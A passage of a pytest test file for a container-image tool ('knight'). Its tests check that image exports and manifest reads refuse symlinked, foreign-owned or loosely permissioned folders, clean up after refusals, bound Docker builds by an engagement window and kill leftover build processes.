    to = tmp_path / "VMS"
    said = rf"^{re.escape(str(to))} is refused: cannot read LIMA_HOME {re.escape(str(home.resolve()))}: "
    with pytest.raises(images.ImageError, match=said):
        images.export_net(to, daemon=daemons.lanes())
    assert cli.main(["net", "images", "export", "--to", str(to)]) == 2
    assert f"cannot read LIMA_HOME {home.resolve()}: " in capsys.readouterr().err
    assert not to.exists() and not home.exists()


# The refusal removed only the leaf it made, so with two levels under the swapped parent the
# folder between them stayed in LIMA_HOME for Lima to list. The two level case failed before that change.
@pytest.mark.parametrize("below", ["images", "deep/images"])
def test_export_refuses_a_to_whose_parent_turns_into_a_link_into_lima_home_before_the_write(tmp_path, monkeypatch, below):
    _export_one(monkeypatch, tmp_path, _save_ok)
    home = tmp_path / "vms"
    parent = tmp_path / "out"
    to = parent / below

    def swap(root=None):
        # After the first check, which found no parent and nothing of LIMA_HOME on the way to the folder.
        parent.symlink_to(home)
        return [("image", PINNED)]

    monkeypatch.setattr(images, "net_images", swap)
    with pytest.raises(images.ImageError, match=rf"^{re.escape(str(to))} is inside LIMA_HOME {re.escape(str(home.resolve()))}, "):
        images.export_net(to, daemon=daemons.lanes())
    # No tar and no manifest, and the folder the export made in LIMA_HOME, which Lima would list, is gone again.
    assert parent.is_symlink() and list(home.iterdir()) == []


# No test had an empty folder that was there before the
# export, so a cleanup that walked on past the first folder it found also removed folders the export never made.
@pytest.mark.parametrize("below", ["kept", "kept/images"])
def test_a_refused_export_leaves_an_empty_folder_that_was_there_before_it(tmp_path, monkeypatch, below):
    _export_one(monkeypatch, tmp_path, _save_ok)
    home = tmp_path / "vms"
    # Empty, and LIMA_HOME's own before the export starts: the --to itself, or a folder above it. Its mode is set, so the
    # export's own check of a folder others may write never decides the case, whatever the umask.
    (home / "kept").mkdir()
    (home / "kept").chmod(0o755)
    parent = tmp_path / "out"
    to = parent / below

    def swap(root=None):
        parent.symlink_to(home)
        return [("image", PINNED)]

    monkeypatch.setattr(images, "net_images", swap)
    with pytest.raises(images.ImageError, match=rf"^{re.escape(str(to))} is inside LIMA_HOME {re.escape(str(home.resolve()))}, "):
        images.export_net(to, daemon=daemons.lanes())
    assert sorted(p.name for p in home.iterdir()) == ["kept"] and list((home / "kept").iterdir()) == []


# The parent check took a parent the operator owns but others may write, and nothing checked the export
# folder itself, so another account could make knight-net-images there before the first export, or own it and swap its
# manifest and tars together afterwards, and the build would trust the manifest it found. Each test below failed
# before that change: the parent was taken, and the folder was written to or read from.

def _foreign(monkeypatch, folder: Path) -> None:
    """lstat reports `folder` as another user's, as one another account made first would be."""
    real = os.lstat

    def lstat(path, *args, **kw):
        st = real(path, *args, **kw)
        if isinstance(path, (str, os.PathLike)) and Path(path) == folder:
            return os.stat_result((st.st_mode, st.st_ino, st.st_dev, st.st_nlink, os.geteuid() + 1, *tuple(st)[5:10]))
        return st

    monkeypatch.setattr(os, "lstat", lstat)


@pytest.mark.parametrize("mode", [0o777, 0o775, 0o757, 0o1777], ids=oct)
def test_the_export_folder_is_refused_when_lima_homes_parent_is_writable_by_others(tmp_path, monkeypatch, mode):
    parent = tmp_path / "open"
    (parent / "vms").mkdir(parents=True)
    parent.chmod(mode)
    folder = parent.resolve() / "knight-net-images"
    monkeypatch.setenv("LIMA_HOME", str(parent / "vms"))
    monkeypatch.setattr(images, "net_images", lambda root=None: pytest.fail("the export read the profiles"))
    said = rf"^{re.escape(str(folder))} is refused: LIMA_HOME's parent {re.escape(str(parent.resolve()))} is writable by its group or by everyone$"
    for call in (images.net_images_folder, lambda: images.export_net(daemon=daemons.lanes()), images.read_net_manifest):
        with pytest.raises(images.ImageError, match=said):
            call()
    assert not folder.exists()


def _export_folder(tmp_path, monkeypatch, kind: str) -> Path:
    """The default export folder beside LIMA_HOME, holding a manifest, made into `kind`."""
    _lima_home(monkeypatch, tmp_path)
    folder = tmp_path / "knight-net-images"
    real = tmp_path / "elsewhere" if kind == "link" else folder
    real.mkdir(parents=True)
    (real / images.NET_MANIFEST).write_text(f"{'a' * 64}  knight-zap-0123456789abcdef.tar  sha256:{'b' * 64}\n")
    if kind == "link":
        folder.symlink_to(real)
    elif kind == "foreign":
        _foreign(monkeypatch, folder)
    elif kind != "mine":
        real.chmod(int(kind, 8))
    return folder


EXPORT_FOLDER_REFUSED = [("link", "it is a symbolic link"), ("foreign", "it is not yours"),
                         ("770", "it is writable by its group or by everyone"),
                         ("707", "it is writable by its group or by everyone"),
                         ("777", "it is writable by its group or by everyone")]


@pytest.mark.parametrize(("kind", "reason"), EXPORT_FOLDER_REFUSED)
def test_the_manifest_read_refuses_an_export_folder_that_is_a_link_or_not_only_yours(tmp_path, monkeypatch, kind, reason):
    folder = _export_folder(tmp_path, monkeypatch, kind)
    with pytest.raises(images.ImageError, match=rf"^{re.escape(str(folder))} is refused: {reason}$"):
        images.read_net_manifest()
    with pytest.raises(images.ImageError, match=rf"^{re.escape(str(folder))} is refused: {reason}$"):
        images.read_net_manifest(folder)


@pytest.mark.parametrize(("kind", "reason"), [kind for kind in EXPORT_FOLDER_REFUSED if kind[0] != "link"])
def test_the_export_refuses_an_existing_folder_that_is_not_only_yours(tmp_path, monkeypatch, kind, reason):
    folder = _export_folder(tmp_path, monkeypatch, kind)
    before = (folder / images.NET_MANIFEST).read_text()
    _export_one(monkeypatch, tmp_path, _save_ok)
    with pytest.raises(images.ImageError, match=rf"^{re.escape(str(folder))} is refused: {reason}$"):
        images.export_net(daemon=daemons.lanes())
    # Nothing is saved into it, and its manifest is left as it was.
    assert sorted(p.name for p in folder.iterdir()) == [images.NET_MANIFEST]
    assert (folder / images.NET_MANIFEST).read_text() == before


def test_the_manifest_read_refuses_an_export_folder_that_is_a_file(tmp_path, monkeypatch):
    monkeypatch.setenv("LIMA_HOME", str(tmp_path / "vms"))
    (tmp_path / "knight-net-images").write_text("not a folder\n")
    with pytest.raises(images.ImageError, match=r"knight-net-images is refused: it is not a folder$"):
        images.read_net_manifest()


def test_the_export_and_the_manifest_read_take_a_folder_only_the_operator_can_write(tmp_path, monkeypatch):
    folder = _export_folder(tmp_path, monkeypatch, "mine")
    folder.chmod(0o755)
    assert images.read_net_manifest() == [("a" * 64, "knight-zap-0123456789abcdef.tar", "sha256:" + "b" * 64)]
    _export_one(monkeypatch, tmp_path, _save_ok)
    assert [row.image for row in images.export_net(daemon=daemons.lanes())] == [PINNED]
    # A missing folder still reads as a missing manifest, with the export to run.
    monkeypatch.setenv("LIMA_HOME", str(tmp_path / "other" / "vms"))
    (tmp_path / "other").mkdir()
    with pytest.raises(images.ImageError, match=r"manifest is missing; run knight net images export"):
        images.read_net_manifest()


def test_export_refuses_a_pinned_image_the_daemon_lacks(tmp_path, monkeypatch):
    # 827: a pinned image not on the lanes daemon refuses before anything is saved.
    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images, "net_images", lambda root=None: [("image", PINNED)])
    monkeypatch.setattr(images, "image_id", lambda ref, *, daemon: None)
    with pytest.raises(images.ImageError, match=r"is not on the lanes daemon"):
        images.export_net(tmp_path / "out", daemon=daemons.lanes())
    assert not (tmp_path / "out").exists()


def _save_ok(cmd, **kw):
    args = dockerargv.args(cmd)
    if args[:2] == ["save", "--output"]:
        Path(args[2]).write_bytes(b"tar")
        return subprocess.CompletedProcess(cmd, 0, "", "")
    raise AssertionError(args)


def test_export_saves_a_pinned_image_the_daemon_holds(tmp_path, monkeypatch):
    # 829: a pinned image that is present is saved and recorded.
    _export_one(monkeypatch, tmp_path, _save_ok)
    rows = images.export_net(tmp_path / "out", daemon=daemons.lanes())
    assert [r.image for r in rows] == [PINNED]
    assert (tmp_path / "out" / images._net_file(PINNED)).is_file()


def test_export_refuses_a_folder_that_is_a_symbolic_link(tmp_path, monkeypatch):
    # 831: the export folder may not be a symbolic link.
    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images, "net_images", lambda root=None: [])
    real = tmp_path / "real"
    real.mkdir()
    link = tmp_path / "link"
    link.symlink_to(real)
    with pytest.raises(images.ImageError, match=r"is a symbolic link"):
        images.export_net(link, daemon=daemons.lanes())


def test_export_reports_an_export_folder_it_cannot_make(tmp_path, monkeypatch):
    # 835: a folder the export cannot create is an ImageError.
    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images, "net_images", lambda root=None: [])
    afile = tmp_path / "afile"
    afile.write_text("x")
    with pytest.raises(images.ImageError, match=r"cannot make the export folder"):
        images.export_net(afile, daemon=daemons.lanes())


def test_export_refuses_an_image_the_daemon_loses_after_it_is_ready(tmp_path, monkeypatch):
    # 841: an image whose id cannot be read before the save is refused.
    state = {"n": 0}

    def image_id(ref, *, daemon):
        state["n"] += 1
        return None if state["n"] >= 2 else IMAGE_ID

    _export_one(monkeypatch, tmp_path, _save_ok, image_id=image_id)
    with pytest.raises(images.ImageError, match=r"has no image .* after it was made ready"):
        images.export_net(tmp_path / "out", daemon=daemons.lanes())


def test_export_closes_the_temp_file_descriptor(tmp_path, monkeypatch):
    # 843: the mkstemp file descriptor is closed; a successful export leaks none.
    _export_one(monkeypatch, tmp_path, _save_ok)
    before = fdlist.count()
    images.export_net(tmp_path / "out", daemon=daemons.lanes())
    after = fdlist.count()
    assert after <= before


def test_export_saves_captured_as_text_without_check(tmp_path, monkeypatch):
    # 848, 849: docker save runs with output captured as text, errors replaced, and check off.
    seen = []

    def run(cmd, **kw):
        if dockerargv.args(cmd)[:2] == ["save", "--output"]:
            seen.append(kw)
            return _save_ok(cmd, **kw)
        raise AssertionError(dockerargv.args(cmd))

    _export_one(monkeypatch, tmp_path, run)
    images.export_net(tmp_path / "out", daemon=daemons.lanes())
    assert seen
    for kw in seen:
        assert kw["capture_output"] is True and kw["text"] is True
        assert kw["errors"] == "replace" and kw["check"] is False


def test_export_reports_a_save_that_times_out(tmp_path, monkeypatch):
    # 851: a docker save that does not finish in time is an ImageError.
    def run(cmd, **kw):
        if dockerargv.args(cmd)[:2] == ["save", "--output"]:
            raise subprocess.TimeoutExpired(cmd, kw["timeout"])
        raise AssertionError(dockerargv.args(cmd))

    _export_one(monkeypatch, tmp_path, run)
    with pytest.raises(images.ImageError, match=r"docker save .* took longer than \d+ seconds"):
        images.export_net(tmp_path / "out", daemon=daemons.lanes())


def test_export_reports_a_save_that_fails(tmp_path, monkeypatch):
    # 853, 854, 863, 864: a docker save that exits non-zero is an ImageError with the daemon's reason, and leaves no
    # half-written temp file behind.
    def run(cmd, **kw):
        if dockerargv.args(cmd)[:2] == ["save", "--output"]:
            return subprocess.CompletedProcess(cmd, 1, "", "Error response from daemon: disk full boom\n")
        raise AssertionError(dockerargv.args(cmd))

    _export_one(monkeypatch, tmp_path, run)
    out = tmp_path / "out"
    with pytest.raises(images.ImageError, match=r"docker save .* failed: .*disk full boom"):
        images.export_net(out, daemon=daemons.lanes())
    assert not list(out.glob(".export-*"))


def test_export_refuses_an_image_that_moves_while_it_is_saved(tmp_path, monkeypatch):
    # 859: an image whose id changes between the save's start and end is refused.
    state = {"n": 0}

    def image_id(ref, *, daemon):
        state["n"] += 1
        return OTHER_ID if state["n"] >= 3 else IMAGE_ID

    _export_one(monkeypatch, tmp_path, _save_ok, image_id=image_id)
    with pytest.raises(images.ImageError, match=r"moved from .* while it was saved"):
        images.export_net(tmp_path / "out", daemon=daemons.lanes())


# --- images.ready builds only when the daemon says the image is not there.
# Before it, any failed docker image inspect read as no image and sent the call to a build of up to BUILD_SECONDS,
# before the call's budget started. Each test below failed before the change: the inspect's failure built the image.


def _inspected(monkeypatch, err: str, builds: list, listed: tuple[int, str]) -> None:
    """A daemon whose label inspect fails with `err`, and whose `image ls` of the tag answers `listed` (exit, stdout)."""

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, listed[0], listed[1], err if listed[0] else "")
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 1, "", err)
        if args[0] == "build":
            builds.append(args)
            return subprocess.CompletedProcess(cmd, 0, "sha256:" + "c" * 64 + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)


DAEMON_TROUBLE = [
    "Error response from daemon: Cannot connect to the Docker daemon at unix:///var/run/docker.sock. Is the docker daemon running?\n",
    "permission denied while trying to connect to the Docker daemon socket\n",
    "Error response from daemon: i/o timeout\n",
    "",
]


@pytest.mark.parametrize("err", DAEMON_TROUBLE, ids=["no-daemon", "permission", "daemon-error", "no-words"])
def test_an_image_ls_that_fails_builds_nothing_and_is_the_daemons(tmp_path, monkeypatch, err):
    # A failed label inspect asks whether the tag is there at all, a question that needs no
    # words of the daemon's answer; an image ls that fails is the daemon's, and nothing is built.
    _box(tmp_path)
    builds: list = []
    _inspected(monkeypatch, err, builds, (1, ""))
    with pytest.raises(daemons.DaemonError, match=r"^docker image ls of knight-box:[0-9a-f]{16} failed, so nothing was built: ") as raised:
        images.ready("box", tmp_path, daemon=daemons.lanes())
    assert builds == [] and not isinstance(raised.value, images.ImageError)


def test_a_failed_inspect_of_a_tag_the_daemon_lists_builds_nothing_and_is_the_daemons(tmp_path, monkeypatch):
    _box(tmp_path)
    builds: list = []
    _inspected(monkeypatch, "Error response from daemon: i/o timeout\n", builds, (0, "24f57ff6c437\n"))
    with pytest.raises(daemons.DaemonError, match=r"^docker image inspect of knight-box:[0-9a-f]{16} failed though the daemon lists it, so nothing was built: "):
        images.ready("box", tmp_path, daemon=daemons.lanes())
    assert builds == []


@pytest.mark.parametrize("err", ["Error: No such image: knight-box:0123456789abcdef\n", "Error: image not known\n", ""], ids=["docker", "other-words", "no-words"])
def test_a_tag_the_daemon_does_not_list_is_built_whatever_its_inspect_said(tmp_path, monkeypatch, err):
    # The absent tag is told by image ls exiting 0 with nothing printed, never by the inspect's words, so an engine
    # that words its missing image otherwise (Podman's "image not known") still builds.
    _box(tmp_path)
    builds: list = []
    _inspected(monkeypatch, err, builds, (0, ""))
    assert images.ready("box", tmp_path, daemon=daemons.lanes()).startswith("knight-box:") and len(builds) == 1


# --- A build inside a call waits at most until the call's window
# ends (images.builds_until). knight tools build and install set no bound and keep BUILD_SECONDS. Each test below
# failed before the change: images had no builds_until, and a build waited BUILD_SECONDS whatever the window.


def _window_built(monkeypatch, seen: list, hang: bool = False) -> None:
    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
        if args[0] == "build":
            seen.append(kw["timeout"])
            if hang:
                raise subprocess.TimeoutExpired(cmd, kw["timeout"])
            return subprocess.CompletedProcess(cmd, 0, "sha256:" + "c" * 64 + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)


def test_a_build_inside_a_call_waits_at_most_until_the_window_ends(tmp_path, monkeypatch):
    from datetime import UTC, datetime, timedelta

    _box(tmp_path)
    seen: list = []
    _window_built(monkeypatch, seen)
    with images.builds_until(datetime.now(UTC) + timedelta(seconds=60)):
        images.ready("box", tmp_path, daemon=daemons.lanes())
    assert len(seen) == 1 and 0 < seen[0] <= 60
    # Outside a call the bound is gone, and a build keeps BUILD_SECONDS.
    images.ready("box", tmp_path, daemon=daemons.lanes())
    assert seen[1] == images.BUILD_SECONDS == 1800


def test_a_build_the_window_would_cut_is_a_build_cut_and_one_with_no_time_left_never_starts(tmp_path, monkeypatch):
    from datetime import UTC, datetime, timedelta

    _box(tmp_path)
    seen: list = []
    _window_built(monkeypatch, seen, hang=True)
    with images.builds_until(datetime.now(UTC) + timedelta(seconds=30)), pytest.raises(images.BuildCut, match=r"^building box did not finish before the engagement window ends at "):
        images.ready("box", tmp_path, daemon=daemons.lanes())
    assert len(seen) == 1 and seen[0] <= 30
    with images.builds_until(datetime.now(UTC) - timedelta(seconds=1)), pytest.raises(images.BuildCut, match=r"^box was not built: the engagement window ended at "):
        images.ready("box", tmp_path, daemon=daemons.lanes())
    assert len(seen) == 1
    assert issubclass(images.BuildCut, images.ImageError)


def test_a_build_inside_a_long_window_still_waits_at_most_build_seconds(tmp_path, monkeypatch):
    # The read's missing test: the 1800 assertion above runs outside builds_until, so a bound that
    # returned the window's seconds whatever they were would pass it. A window a day long keeps BUILD_SECONDS.
    from datetime import UTC, datetime, timedelta

    _box(tmp_path)
    seen: list = []
    _window_built(monkeypatch, seen)
    with images.builds_until(datetime.now(UTC) + timedelta(days=1)):
        images.ready("box", tmp_path, daemon=daemons.lanes())
    assert seen == [images.BUILD_SECONDS]


def test_a_cut_build_leaves_no_process_of_its_group_behind(tmp_path, real_run_build):
    # subprocess.run kills the docker command line alone at its timeout, and the buildx plugin it
    # started runs on. _run_build starts the build in a session of its own and kills every group that names the build's
    # private copy folder. Here a child names it, as the plugin does, and starts a grandchild that does not; both go.
    import os
    import signal
    import time

    marker, pid_file = str(tmp_path / "copy"), tmp_path / "grandchild.pid"
    argv = ["/bin/sh", "-c", f'/bin/sh -c "sleep 30 & echo \\$! > {pid_file}; wait" child "$1" & exec sleep 30', "sh", marker]
    try:
        with pytest.raises(subprocess.TimeoutExpired):
            images._run_build(argv, timeout=1, env=dict(os.environ))
        grandchild = int(pid_file.read_text())
        deadline = time.monotonic() + 3
        while time.monotonic() < deadline:
            try:
                os.kill(grandchild, 0)
            except ProcessLookupError:
                break
            time.sleep(0.05)
        with pytest.raises(ProcessLookupError):
            os.kill(grandchild, 0)
    finally:
        if pid_file.exists():
            try:
                os.kill(int(pid_file.read_text()), signal.SIGKILL)
            except (ProcessLookupError, ValueError):
                pass


# --- The cut kills the build's own session group on every host, and Ctrl-C and the wall clock reach it


def _family(tmp_path):
    """A build stand-in: a child that names the private copy folder, as the buildx plugin does, and starts a grandchild
    that does not; the argv, and the file the grandchild writes its pid to."""
    marker, pid_file = str(tmp_path / "copy"), tmp_path / "grandchild.pid"
    argv = ["/bin/sh", "-c", f'/bin/sh -c "sleep 30 & echo \\$! > {pid_file}; wait" child "$1" & exec sleep 30', "sh", marker]
    return argv, pid_file


def _ended(pid_file, bound=3.0):
    """Whether the grandchild whose pid `pid_file` holds is gone within `bound` seconds; a grandchild that never wrote
    its pid fails the test."""
    import time

    assert pid_file.exists(), "the grandchild never started"
    pid, deadline = int(pid_file.read_text()), time.monotonic() + bound
    while time.monotonic() < deadline:
        try:
            os.kill(pid, 0)
        except ProcessLookupError:
            return True
        time.sleep(0.05)
    return False


def _reap(pid_file):
    import signal

    if pid_file.exists():
        with contextlib.suppress(ProcessLookupError, ValueError):
            os.kill(int(pid_file.read_text()), signal.SIGKILL)


def test_a_cut_build_kills_its_own_session_group_with_no_proc_to_read(tmp_path, real_run_build, monkeypatch):
    # A Mac has no /proc, so the scan finds nothing there; the cut
    # kills the session the build started as, by the docker command line's pid, before it is reaped.
    monkeypatch.setattr(images, "_kill_build_group", lambda context: [])
    argv, pid_file = _family(tmp_path)
    try:
        with pytest.raises(subprocess.TimeoutExpired):
            images._run_build(argv, timeout=1, env=dict(os.environ))
        assert _ended(pid_file)
    finally:
        _reap(pid_file)


def test_a_build_is_started_with_popen_in_a_session_of_its_own_and_read_with_errors_replaced(real_run_build, monkeypatch):
    seen = {}

    class Started:
        pid, returncode = 4242, 0

        def __init__(self, argv, **kw):
            seen.update(kw, argv=argv)

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def communicate(self, timeout=None):
            return "built\n", ""

    monkeypatch.setattr(images.subprocess, "Popen", Started)
    done = images._run_build(["docker", "build", "copy"], timeout=5, env={"A": "1"})
    assert (done.args, done.returncode, done.stdout, done.stderr) == (["docker", "build", "copy"], 0, "built\n", "")
    assert seen == {"argv": ["docker", "build", "copy"], "stdout": subprocess.PIPE, "stderr": subprocess.PIPE, "text": True,
                    "errors": "replace", "env": {"A": "1"}, "start_new_session": True}


@pytest.mark.parametrize("interrupt", [KeyboardInterrupt, SystemExit], ids=["ctrl-c", "exit"])
def test_an_interrupted_build_kills_its_group_and_the_interrupt_goes_on(tmp_path, real_run_build, monkeypatch, interrupt):
    # The build has no terminal of its own, so Ctrl-C reaches Knight
    # alone; whatever ends the wait, the build's group is killed and the interrupt is raised on.
    import time

    argv, pid_file = _family(tmp_path)
    waited = subprocess.Popen.communicate

    def interrupted(self, input=None, timeout=None):
        deadline = time.monotonic() + 5
        while not pid_file.exists() and time.monotonic() < deadline:
            time.sleep(0.05)
        raise interrupt()

    monkeypatch.setattr(subprocess.Popen, "communicate", interrupted)
    try:
        started = time.monotonic()
        with pytest.raises(interrupt):
            images._run_build(argv, timeout=60, env=dict(os.environ))
        monkeypatch.setattr(subprocess.Popen, "communicate", waited)
        # The build's sleeps run 30 seconds: ended within a few, they were killed, never waited out.
        assert _ended(pid_file) and time.monotonic() - started < 10
    finally:
        _reap(pid_file)


def test_a_build_is_cut_at_the_window_s_wall_clock_end_though_the_monotonic_clock_stood_still(tmp_path, real_run_build, monkeypatch):
    # A host that sleeps through the window's end moves the wall
    # clock and not the monotonic one, so the build waits in short slices and reads the wall clock after each, as the
    # guard does.
    import time
    from datetime import UTC, datetime, timedelta

    from knight import credential

    monkeypatch.setattr(images, "BUILD_SLICE", 0.2)
    end = datetime.now(UTC) + timedelta(hours=1)
    argv, pid_file = _family(tmp_path)
    # The wall clock jumps past the end once the build is under way; the monotonic clock is left alone.
    monkeypatch.setattr(credential, "_now", lambda: end + timedelta(seconds=1) if pid_file.exists() else end - timedelta(minutes=59))
    started = time.monotonic()
    try:
        with pytest.raises(subprocess.TimeoutExpired):
            images._run_build(argv, timeout=60, env=dict(os.environ), until=end)
        assert _ended(pid_file) and time.monotonic() - started < 10
    finally:
        _reap(pid_file)


def test_a_build_in_a_long_window_that_the_wall_clock_cut_is_a_build_cut(tmp_path, monkeypatch):
    # Item 3, its caller: a window a day long bounds the build at BUILD_SECONDS, and a build the wall clock cut at the
    # window's end is the window's (BuildCut), not a slow build.
    from datetime import UTC, datetime, timedelta

    from knight import credential

    _box(tmp_path)
    seen: list = []
    _window_built(monkeypatch, seen)
    end = datetime.now(UTC) + timedelta(days=1)

    def cut(argv, *, timeout, env, until=None):
        seen.append((timeout, until))
        monkeypatch.setattr(credential, "_now", lambda: end + timedelta(seconds=1))
        raise subprocess.TimeoutExpired(argv, timeout)

    monkeypatch.setattr(images, "_run_build", cut)
    with images.builds_until(end), pytest.raises(images.BuildCut, match=r"^building box did not finish before the engagement window ends at "):
        images.ready("box", tmp_path, daemon=daemons.lanes())
    assert seen == [(images.BUILD_SECONDS, end)]


# --- The images knight-re loads, exported from the lanes daemon -----------------------
# Each test below failed before its change: images.py had no re_images, re_images_folder, read_re_manifest or export_re,
# knight took no re images export, and ready refused every image on knight-re before reading anything.

# A name of its own: a second OTHER_ID here would change the id every test above reads when it runs.
RE_OTHER_ID = "sha256:" + "d" * 64


def test_re_images_are_each_re_profiles_build_folder_once_and_a_pinned_image_is_refused(tmp_path, monkeypatch):
    # No egress guard and no holder join them: a reverse engineering call has no network, and its memory verdict on
    # knight-re comes with its memory verdict. A pinned image is refused until a Mac run shows knight-re keeps its digest.
    folder = tmp_path / "profiles" / "re"
    folder.mkdir(parents=True)
    for name in ("ghidra.yaml", "ghidra.export.yaml", "identify.yaml"):
        (folder / name).write_text("{}\n")
    named = {"ghidra": {"build": "ghidra"}, "identify": {"build": "re-identify"}}
    seen = []

    def load(lane, tool, root=None, catalog_profile=None):
        seen.append((lane, tool, catalog_profile))
        return profile.Profile(named[tool])

    monkeypatch.setattr(profile, "load", load)
    assert images.re_images(tmp_path) == [("build", "ghidra"), ("build", "re-identify")]
    assert seen == [("re", "ghidra", "export"), ("re", "ghidra", None), ("re", "identify", None)]
    named["identify"] = {"image": PINNED}
    with pytest.raises(images.ImageError, match=r"^profiles/re/identify\.yaml names a pinned image, and only images Knight builds from a folder reach knight-re$"):
        images.re_images(tmp_path)


def test_with_no_re_profile_the_export_refuses_and_writes_nothing(tmp_path, monkeypatch):
    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran"))
    assert images.re_images(tmp_path) == []
    with pytest.raises(images.ImageError, match=r"^no profile names an image a knight-re call runs, so knight re images export has nothing to save; nothing was written$"):
        images.export_re(tmp_path / "out", daemon=daemons.lanes(), root=tmp_path)
    assert not (tmp_path / "out").exists()


def test_re_images_export_writes_a_manifest_line_knight_re_load_accepts(tmp_path, monkeypatch, capsys):
    from knight import cli

    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images, "re_images", lambda root=None: [("build", "guard")])
    saved = []
    ids = _lanes_holds(monkeypatch, ["guard"], saved)
    fakebackend.installed()
    assert cli.main(["re", "images", "export"]) == 0
    # Beside LIMA_HOME, never in it, and apart from knight-net's folder.
    folder = tmp_path / "knight-re-images"
    assert list((tmp_path / "vms").iterdir()) == [] and not (tmp_path / "knight-net-images").exists()
    assert f"{folder / 'manifest'}" in capsys.readouterr().out
    tag = images.tag("guard")
    assert saved == [tag]
    [line] = (folder / "manifest").read_text().splitlines()
    m = NET_MANIFEST_LINE.fullmatch(line)
    assert m, f"sandbox/vm/knight-re.sh load would refuse {line!r}"
    assert hashlib.sha256((folder / m["file"]).read_bytes()).hexdigest() == m["sha"]
    # The tar is named as ready on knight-re looks it up, and its line holds the id the lanes daemon gave the tag.
    assert (m["file"], m["id"]) == (images._net_file(tag), ids[tag])
    assert images.read_re_manifest() == [(m["sha"], m["file"], m["id"])]
    assert (folder.stat().st_mode & 0o777) == 0o700 and all((p.stat().st_mode & 0o077) == 0 for p in folder.iterdir())


def test_re_export_runs_on_the_lanes_daemon_only(tmp_path, monkeypatch):
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran"))
    for daemon in (daemons.Daemon("knight-net", NET_DAEMON), daemons.Daemon("knight-re", RE_DAEMON)):
        with pytest.raises(images.ImageError, match=rf"^knight re images export runs on the lanes daemon only, not {daemon.name}"):
            images.export_re(tmp_path / "out", daemon=daemon)
    assert not (tmp_path / "out").exists()


def _re_box(monkeypatch, tmp_path, lines=None):
    """box's folder, LIMA_HOME at tmp_path/vms, and knight-re's manifest beside it, owner-only, holding `lines`, by
    default the one line the export writes for box at its hash now with IMAGE_ID. Returns (full, wanted)."""
    _lima_home(monkeypatch, tmp_path)
    _bake_box(tmp_path)
    full = images.source_sha256("box", tmp_path)
    wanted = f"knight-box:{full[:16]}"
    if lines is None:
        lines = [f"{'a' * 64}  {images._net_file(wanted)}  {IMAGE_ID}\n"]
    folder = tmp_path / "knight-re-images"
    folder.mkdir(mode=0o700)
    (folder / "manifest").write_text("".join(lines))
    (folder / "manifest").chmod(0o600)
    return full, wanted


def _re_holds(monkeypatch, wanted, *, held, label):
    """knight-re's daemon, faked: it gives `wanted` the id `held`, or holds no such image when `held` is None, with
    `label` in its knight.src label. Each docker command is kept; any but an image inspect or ls fails the test."""
    seen = []

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        seen.append(args)
        assert kw.get("timeout"), f"docker {args} has no time limit"
        assert kw.get("env", {}).get("DOCKER_CONFIG"), f"docker {args} ran without the empty DOCKER_CONFIG"
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if args[:2] == ["image", "inspect"] and args[-1] == wanted:
            if held is None:
                return subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
            return subprocess.CompletedProcess(cmd, 0, (held if args[3] == "{{.Id}}" else label) + "\n", "")
        raise AssertionError(f"docker {args} ran on knight-re")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    return seen, daemons.Daemon("knight-re", RE_DAEMON)


def test_ready_on_knight_re_uses_a_loaded_image_with_its_label_and_refuses_a_build(tmp_path, monkeypatch):
    full, wanted = _re_box(monkeypatch, tmp_path)
    seen, daemon = _re_holds(monkeypatch, wanted, held=IMAGE_ID, label=full)
    assert images.ready("box", tmp_path, daemon=daemon) == wanted
    assert images.ready("box", tmp_path, daemon=daemon, bound=images.build_ref("box", full)) == wanted
    # Only questions about the image: no build, no pull, no load.
    assert seen and all(args[:2] == ["image", "inspect"] for args in seen), seen
    # An install builds, so it is refused before the folder is read or knight-re is asked anything.
    seen.clear()
    with pytest.raises(images.ImageError, match=RE_REFUSED + r"gone cannot be used there: an install builds its image, and nothing is built on knight-re$"):
        images.ready("gone", tmp_path, daemon=daemon, installing=True)
    assert seen == []


@pytest.mark.parametrize(("held", "label", "why"), [
    (RE_OTHER_ID, None, r"{wanted} is sha256:dddddddddddd on knight-re, and knight re images export recorded sha256:aaaaaaaaaaaa"),
    (None, None, r"{wanted} is not on knight-re"),
    (IMAGE_ID, "0" * 64, r"{wanted} on knight-re does not carry its folder hash in its knight\.src label"),
], ids=["another id", "missing", "another label"])
def test_ready_on_knight_re_refuses_an_image_that_is_not_the_one_exported_and_builds_nothing(tmp_path, monkeypatch, held, label, why):
    # A wrong image, or none, under the tag: the id the Mac recorded is the one knight-re must give it.
    full, wanted = _re_box(monkeypatch, tmp_path)
    seen, daemon = _re_holds(monkeypatch, wanted, held=held, label=label or full)
    reload = r"; run knight re images export, then sandbox/vm/knight-re\.sh build on a knight-re that has run no call, or delete, create and build on one that has$"
    with pytest.raises(images.ImageError, match=RE_REFUSED + r"box cannot be used there: " + why.format(wanted=re.escape(wanted)) + reload):
